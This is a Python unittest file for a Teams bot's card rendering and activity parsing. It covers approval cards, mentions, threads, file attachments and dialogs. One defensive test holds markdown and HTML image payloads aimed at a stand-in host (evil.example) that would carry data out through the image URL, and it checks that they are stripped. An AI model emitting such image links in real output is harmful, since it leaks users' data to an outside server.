"""Teams render/parse: golden payloads shaped like the ones in the official docs."""
import copy
import json
import unittest

from bot import cards
from bot.messenger import Button, Card, Confirm, Form
from bot.teams import render

APP = "11111111-2222-3333-4444-555555555555"
BOT = "28:" + APP
JUN = "29:1jun-AbCdEf"
MINJI = "29:1minji-GhIjKl"
SVC = "https://smba.trafficmanager.net/kr/"
TENANT = "aaaaaaaa-0000-0000-0000-000000000001"


def base(**over):
    act = {"type": "message", "id": "1700000000001", "timestamp": "2026-12-14T01:02:03.1234567Z",
           "channelId": "msteams", "serviceUrl": SVC,
           "from": {"id": JUN, "name": "Jun Kim", "aadObjectId": "bbbbbbbb-1111-2222-3333-444444444444"},
           "conversation": {"conversationType": "personal", "tenantId": TENANT, "id": "a:1AbCdEf"},
           "recipient": {"id": BOT, "name": "알잘"},
           "channelData": {"tenant": {"id": TENANT}}, "locale": "ko-KR"}
    act.update(over)
    return act


CHANNEL = {"conversationType": "channel", "isGroup": True, "tenantId": TENANT,
           "id": "19:chan@thread.tacv2;messageid=1700000000000"}


class OutboundTest(unittest.TestCase):
    def test_approval_card_is_an_adaptive_card_with_submit_actions(self):
        card = cards.approval_card({"id": "APR-0001", "title": "노트북", "owner": "@jun", "amount": 1500000,
                                    "payment_method": "corp_card"})
        content = render.card_content(card, cards.FORM_ACTIONS)
        self.assertEqual((content["type"], content["version"]), ("AdaptiveCard", "1.4"))
        self.assertEqual(content["body"][0]["text"], "**품의 승인 요청** APR-0001 노트북")   # code spans stripped
        approve, reject = content["actions"]
        self.assertEqual(approve["style"], "positive")
        self.assertEqual(approve["data"]["aljal"]["action"], "approval_approve")
        self.assertEqual(approve["data"]["aljal"]["confirm"]["yes"], "승인")
        self.assertEqual(approve["data"]["msteams"], {"type": "task/fetch"})     # confirm -> dialog
        self.assertEqual(reject["style"], "destructive")
        self.assertEqual(reject["data"]["msteams"], {"type": "task/fetch"})      # a FORM_ACTION -> dialog
        json.dumps(content)

    def test_plain_button_has_no_task_fetch(self):
        card = Card("t", "**제목**", ("본문",), (Button("확인", "expense_confirm", "EXP-1", "primary"),))
        a = render.card_content(card, cards.FORM_ACTIONS)["actions"][0]
        self.assertNotIn("msteams", a["data"])
        self.assertEqual(a["data"], {"aljal": {"action": "expense_confirm", "value": "EXP-1"}})

    def test_closed_card_has_footer_and_no_actions(self):
        card = Card("t", "제목", ("a",), (Button("확인", "x", "1"),)).closed("확인됨 — @jun")
        content = render.card_content(card)
        self.assertNotIn("actions", content)
        self.assertEqual(content["body"][-1]["text"], "확인됨 — @jun")
        self.assertTrue(content["body"][-1]["isSubtle"])

    def test_quote_and_newlines_in_blocks(self):
        content = render.card_content(Card("t", "제목", ("> 인용\n둘째 줄", "• 항목")))
        self.assertEqual(content["body"][1]["text"], "▎ 인용\n\n둘째 줄")

    def test_message_activity_for_card_and_text(self):
        act = render.message_activity(Card("요약", "제목"))
        self.assertEqual(act["type"], "message")
        self.assertEqual(act["summary"], "요약")
        self.assertEqual(act["attachments"][0]["contentType"], render.ADAPTIVE)
        self.assertEqual(render.message_activity("안녕 **하세요**"),
                         {"type": "message", "text": "안녕 **하세요**", "textFormat": "markdown"})

    def test_model_written_images_are_not_drawn(self):
        """An image the client fetches by itself would carry whatever the model put in its address."""
        said = ('요약 ![x](https://evil.example/?d=APR) ![ref][1] !![y](u) <img src="https://evil.example/a">'
                ' < IMG src=u> <image href=u> [링크](https://example.com) 1 < 2')
        for where, got in (("message", render.message_activity(said)["text"]),
                           ("card", json.dumps(render.card_content(Card("t", said, (said,), footer=said)),
                                               ensure_ascii=False))):
            with self.subTest(where):
                self.assertNotIn("![", got)
                self.assertNotRegex(got.lower(), r"<\s*(img|image)")
                self.assertIn("[링크](https://example.com)", got)   # links and plain text stay
                self.assertIn("1 < 2", got)

    def test_mentions_become_at_tags_and_entities(self):
        act = render.message_activity(f"<@{MINJI}> 확인 부탁드려요", names={MINJI: "민지"})
        self.assertEqual(act["text"], "<at>민지</at> 확인 부탁드려요")
        self.assertEqual(act["entities"], [{"type": "mention", "text": "<at>민지</at>",
                                            "mentioned": {"id": MINJI, "name": "민지"}}])
        card = render.card_content(Card("t", "제목", (f"담당 <@{MINJI}>",)), names={MINJI: "민지"})
        self.assertEqual(card["msteams"]["entities"][0]["mentioned"]["id"], MINJI)
        self.assertIn("<at>민지</at>", card["body"][1]["text"])

    def test_buttons_past_six_go_into_action_sets_and_huge_cards_are_refused(self):
        many = render.card_content(Card("t", "x", (), tuple(Button(str(i), "a", str(i)) for i in range(8))))
        self.assertEqual([a["title"] for a in many["actions"]], ["0", "1", "2", "3", "4", "5"])
        self.assertEqual(many["body"][-1]["type"], "ActionSet")
        self.assertEqual([a["title"] for a in many["body"][-1]["actions"]], ["6", "7"])
        with self.assertRaises(ValueError):
            render.card_content(Card("t", "x", (), tuple(Button(str(i), "a", str(i)) for i in range(25))))
        huge = Card("t", "x", tuple("가" * 1500 for _ in range(40)))
        with self.assertRaises(ValueError):
            render.card_content(huge)

    def test_long_cards_are_cut_not_dropped(self):
        content = render.card_content(Card("t", "x", tuple(f"줄 {i}" for i in range(50))))
        self.assertIn("외 10줄", content["body"][-1]["text"])

    def test_form_dialog_is_a_continue_task_with_one_input(self):
        form = cards.reject_form("APR-0001", "a:1AbCdEf", "1700000000001")
        resp = render.form_dialog(form)
        value = resp["task"]["value"]
        self.assertEqual(resp["task"]["type"], "continue")
        self.assertEqual(value["card"]["contentType"], render.ADAPTIVE)
        card = value["card"]["content"]
        self.assertEqual(card["body"][0]["type"], "Input.Text")
        self.assertEqual(card["body"][0]["id"], "text")
        self.assertEqual(card["actions"][0]["data"]["aljal_form"],
                         {"kind": cards.VIEW_APPROVAL_REJECT, "meta": form.meta,
                          "shown": {"title": form.title, "label": form.label, "placeholder": form.placeholder}})
        err = render.form_dialog(form, error="사유가 필요합니다")["task"]["value"]["card"]["content"]["body"]
        self.assertEqual(err[0]["text"], "사유가 필요합니다")

    def test_confirm_dialog_and_message_task(self):
        resp = render.confirm_dialog({"title": "승인할까요?", "text": "`APR-1` 150만원", "yes": "승인"}, "approval_approve", "APR-1")
        card = resp["task"]["value"]["card"]["content"]
        self.assertEqual(card["body"][0]["text"], "APR-1 150만원")
        self.assertEqual(card["actions"][0]["data"], {"aljal": {"action": "approval_approve", "value": "APR-1", "confirmed": True}})
        self.assertEqual(render.message_task("이미 처리된 카드입니다"), {"task": {"type": "message", "value": "이미 처리된 카드입니다"}})


class InboundTest(unittest.TestCase):
    def test_dm_message(self):
        p = render.parse_activity(base(text="점심 영수증이에요"), APP)
        self.assertEqual(p["kind"], "message")
        inc = p["incoming"]
        self.assertEqual((inc["user"], inc["channel"], inc["id"], inc["text"]), (JUN, "a:1AbCdEf", "1700000000001", "점심 영수증이에요"))
        self.assertTrue(inc["is_dm"] and inc["addressed"])
        self.assertIsNone(inc["thread"])
        self.assertAlmostEqual(inc["time"], 1797210123.123456, places=3)   # 2026-12-14T01:02:03.123Z
        self.assertEqual(p["ref"]["aad_object_id"], "bbbbbbbb-1111-2222-3333-444444444444")
        self.assertEqual(p["ref"]["service_url"], SVC)
        self.assertEqual(p["ref"]["tenant_id"], TENANT)

    def test_channel_mention_removes_bot_and_keeps_others(self):
        act = base(conversation=CHANNEL, text=f"<at>알잘</at> <at>민지</at> 에게 업무 부탁&nbsp;해 주세요",
                   entities=[{"type": "mention", "text": "<at>알잘</at>", "mentioned": {"id": BOT, "name": "알잘"}},
                             {"type": "mention", "text": "<at>민지</at>", "mentioned": {"id": MINJI, "name": "민지"}}])
        p = render.parse_activity(act, APP)
        inc = p["incoming"]
        self.assertEqual(inc["text"], f"<@{MINJI}> 에게 업무 부탁 해 주세요")
        self.assertTrue(inc["addressed"])
        self.assertFalse(inc["is_dm"])
        self.assertEqual(inc["mentions"], [MINJI])
        self.assertEqual(inc["channel"], "19:chan@thread.tacv2")       # without ;messageid=
        self.assertEqual((inc["in_thread"], inc["thread"], inc["reply_to"]), ("1700000000000",) * 3)
        self.assertEqual(inc["conversation"], "thread:19:chan@thread.tacv2:1700000000000")

    def test_top_level_channel_post_starts_its_own_thread(self):
        conv = dict(CHANNEL, id="19:chan@thread.tacv2")
        inc = render.parse_activity(base(conversation=conv, text="안녕"), APP)["incoming"]
        self.assertIsNone(inc["in_thread"])
        self.assertEqual((inc["thread"], inc["reply_to"]), ("1700000000001", "1700000000001"))
        self.assertFalse(inc["addressed"])      # RSC delivers unmentioned channel messages

    def test_group_chat_reply_chain(self):
        conv = {"conversationType": "groupChat", "isGroup": True, "tenantId": TENANT, "id": "19:grp@thread.v2"}
        inc = render.parse_activity(base(conversation=conv, text="네", replyToId="1699"), APP)["incoming"]
        self.assertEqual(inc["conversation"], "reply:1699")
        self.assertFalse(inc["is_dm"])

    def test_file_in_personal_chat(self):
        act = base(text="", attachments=[
            {"contentType": "text/html", "content": "<p></p>"},
            {"contentType": render.FILE_DOWNLOAD, "name": "영수증.pdf", "contentUrl": "https://x.sharepoint.com/personal/a/영수증.pdf",
             "content": {"downloadUrl": "https://contoso-my.sharepoint.com/personal/a/_layouts/download.aspx?UniqueId=1150D938&tempauth=abc",
                         "uniqueId": "1150D938-8870-4044-9F2C-5BBDEBA70C8C", "fileType": "pdf", "tenantId": "cccccccc-0000-0000-0000-000000000003"}}])
        p = render.parse_activity(act, APP)
        self.assertEqual(p["kind"], "message")
        f = p["incoming"]["files"][0]
        self.assertEqual((f["name"], f["filetype"], f["mimetype"], f["source"]), ("영수증.pdf", "pdf", "application/pdf", "file"))
        self.assertEqual(f["id"], "1150D938-8870-4044-9F2C-5BBDEBA70C8C")
        self.assertEqual(f["tenant_id"], "cccccccc-0000-0000-0000-000000000003")
        self.assertTrue(f["url"].startswith("https://contoso-my.sharepoint.com/"))

    def test_inline_image_uses_connector_token(self):
        act = base(text="", attachments=[{"contentType": "image/png", "contentUrl": SVC + "v3/attachments/0-abc/views/original", "name": "image.png"}])
        f = render.parse_activity(act, APP)["incoming"]["files"][0]
        self.assertEqual((f["source"], f["mimetype"], f["tenant_id"]), ("connector", "image/png", TENANT))

    def test_bots_edits_and_empty_events_are_ignored(self):
        for act in (base(text="hi", **{"from": {"id": BOT, "role": "bot"}}), base(type="messageUpdate", text="x"),
                    base(type="typing"), base(text="   "), base(type="messageReaction")):
            self.assertEqual(render.parse_activity(act, APP)["kind"], "ignore", act["type"])

    def test_plain_button_click_is_a_message_with_value(self):
        act = base(text=None, replyToId="1700000000000", conversation=CHANNEL,
                   value={"aljal": {"action": "expense_confirm", "value": "EXP-1"}})
        p = render.parse_activity(act, APP)
        self.assertEqual(p["kind"], "click")
        self.assertEqual(p["click"], {"action_id": "expense_confirm", "value": "EXP-1", "user": JUN,
                                      "channel": "19:chan@thread.tacv2", "message": "1700000000000", "confirmed": False})

    def test_confirm_button_answers_with_a_dialog_straight_away(self):
        card = cards.approval_card({"id": "APR-0001", "title": "t", "amount": 100000})
        data = render.card_content(card, cards.FORM_ACTIONS)["actions"][0]["data"]
        act = base(type="invoke", name="task/fetch", value={"data": data, "context": {"theme": "default"}}, replyToId="1700000000000")
        p = render.parse_activity(act, APP)
        self.assertEqual(p["kind"], "dialog_request")
        self.assertEqual(p["response"]["task"]["type"], "continue")
        self.assertEqual(p["click"]["action_id"], "approval_approve")
        self.assertFalse(p["click"]["confirmed"])

    def test_form_button_needs_the_core_to_answer(self):
        data = {"aljal": {"action": "approval_reject", "value": "APR-0001"}, "msteams": {"type": "task/fetch"}}
        p = render.parse_activity(base(type="invoke", name="task/fetch", value={"data": data}), APP)
        self.assertEqual((p["kind"], p["response"], p["confirm"]), ("dialog_request", None, None))
        self.assertEqual(p["click"]["value"], "APR-0001")

    def test_confirmed_submit_is_a_click(self):
        yes = render.confirm_dialog({"yes": "승인"}, "approval_approve", "APR-1")["task"]["value"]["card"]["content"]["actions"][0]["data"]
        p = render.parse_activity(base(type="invoke", name="task/submit", value={"data": yes}), APP)
        self.assertEqual(p["kind"], "click")
        self.assertTrue(p["click"]["confirmed"])

    def test_form_submit(self):
        form = cards.reject_form("APR-0001", "a:1", "170")
        data = copy.deepcopy(render.form_dialog(form)["task"]["value"]["card"]["content"]["actions"][0]["data"])
        data["text"] = "  예산 초과  "
        p = render.parse_activity(base(type="invoke", name="task/submit", value={"data": data}), APP)
        self.assertEqual(p["kind"], "submission")
        self.assertEqual(p["submission"], {"form": cards.VIEW_APPROVAL_REJECT, "user": JUN, "text": "예산 초과", "meta": form.meta,
                                           "shown": {"title": form.title, "label": form.label, "placeholder": form.placeholder}})

    def test_unknown_invoke_is_ignored(self):
        self.assertEqual(render.parse_activity(base(type="invoke", name="composeExtension/query", value={}), APP)["kind"], "ignore")

    def test_install_events(self):
        act = base(type="conversationUpdate", membersAdded=[{"id": BOT}])
        self.assertEqual(render.parse_activity(act, APP)["kind"], "installed")
        self.assertEqual(render.parse_activity(base(type="conversationUpdate", membersAdded=[{"id": MINJI}]), APP)["kind"], "ignore")
        self.assertEqual(render.parse_activity(base(type="installationUpdate", action="add"), APP)["kind"], "installed")


if __name__ == "__main__":
    unittest.main()
